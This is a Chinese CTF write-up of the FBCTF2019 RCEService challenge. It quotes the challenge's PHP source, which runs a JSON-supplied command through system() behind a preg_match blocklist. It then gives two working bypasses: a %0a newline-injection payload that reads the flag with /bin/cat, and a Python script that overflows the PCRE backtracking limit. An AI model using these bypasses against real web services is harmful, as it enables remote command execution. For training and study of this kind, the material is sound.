---
title: "[FBCTF2019]RCEService"
category: "笔记"
date: "2024-05-30T03:42:00+08:00"
slug: "buu-fbctf2019-rceservice"
excerpt: "考点：%0a绕过。打开之后他给我们提示了json,不妨直接尝试注入 可以发现他给我们了回显 那么接着尝试输入 发现报错了，显然是有特殊符号被ban了，在网上找到了一篇文章看到了这道题目的源码…"
tags: ["CTF","BUUCTF","Web"]
image: "/assets/template/cover-cozy.jpeg"
cardPosition: "50% 50%"
---

## 考点：%0a绕过

![](/assets/legacy/625b040da12b.webp)

打开之后他给我们提示了json,不妨直接尝试注入

```
?cmd={"cmd":"ls"}
```

可以发现他给我们了回显

![](/assets/legacy/7e0ce1ae06c3.webp)

那么接着尝试输入

```
?cmd={"cmd":"ls /"}
```

发现报错了，显然是有特殊符号被ban了，在网上找到了一篇文章看到了这道题目的源码

```php
<?php

putenv('PATH=/home/rceservice/jail');

if (isset($_REQUEST['cmd'])) {
  $json = $_REQUEST['cmd'];

  if (!is_string($json)) {
    echo 'Hacking attempt detected<br/><br/>';
  } elseif (preg_match('/^.*(alias|bg|bind|break|builtin|case|cd|command|compgen|complete|continue|declare|dirs|disown|echo|enable|eval|exec|exit|export|fc|fg|getopts|hash|help|history|if|jobs|kill|let|local|logout|popd|printf|pushd|pwd|read|readonly|return|set|shift|shopt|source|suspend|test|times|trap|type|typeset|ulimit|umask|unalias|unset|until|wait|while|[\x00-\x1FA-Z0-9!#-\/;-@\[-`|~\x7F]+).*$/', $json)) {
    echo 'Hacking attempt detected<br/><br/>';
  } else {
    echo 'Attempting to run command:<br/>';
    $cmd = json_decode($json, true)['cmd'];
    if ($cmd !== NULL) {
      system($cmd);
    } else {
      echo 'Invalid input';
    }
    echo '<br/><br/>';
  }
}

?>
```

这里有两种办法

### 法1

可以看到是preg\_match()函数进行的过滤，但是题目中没有换行匹配，所以我们可以使用%0a绕过过滤
经过查询可以得到flag的路径为/bin/home/rceservice/flag
但是直接用cat 指令是没办法输出结果的，但是在/bin目录下看到了cat，所以说应该是题目的环境变量被改掉了，那么我们只能通过/bin/cat去调用cat再去输出
最后的payload为：

```
?cmd={%0A"cmd":"/bin/cat /home/rceservice/flag"%0A}
```

### 法二

利用回溯的方法直接进行查找
直接上脚本

```python
import requests

payload = '{"cmd":"/bin/cat /home/rceservice/flag ","nayi":"' + "a" * (1000000) + '"}'  # 超过一百万，这里写一千万不会出结果。

res = requests.post("http://14cc40ec-3eb1-4549-b1a8-d369d671b411.node5.buuoj.cn:81/", data={"cmd": payload})
print(res.text)
```

![](/assets/legacy/5368ca1eaf67.webp)

最后得到flag
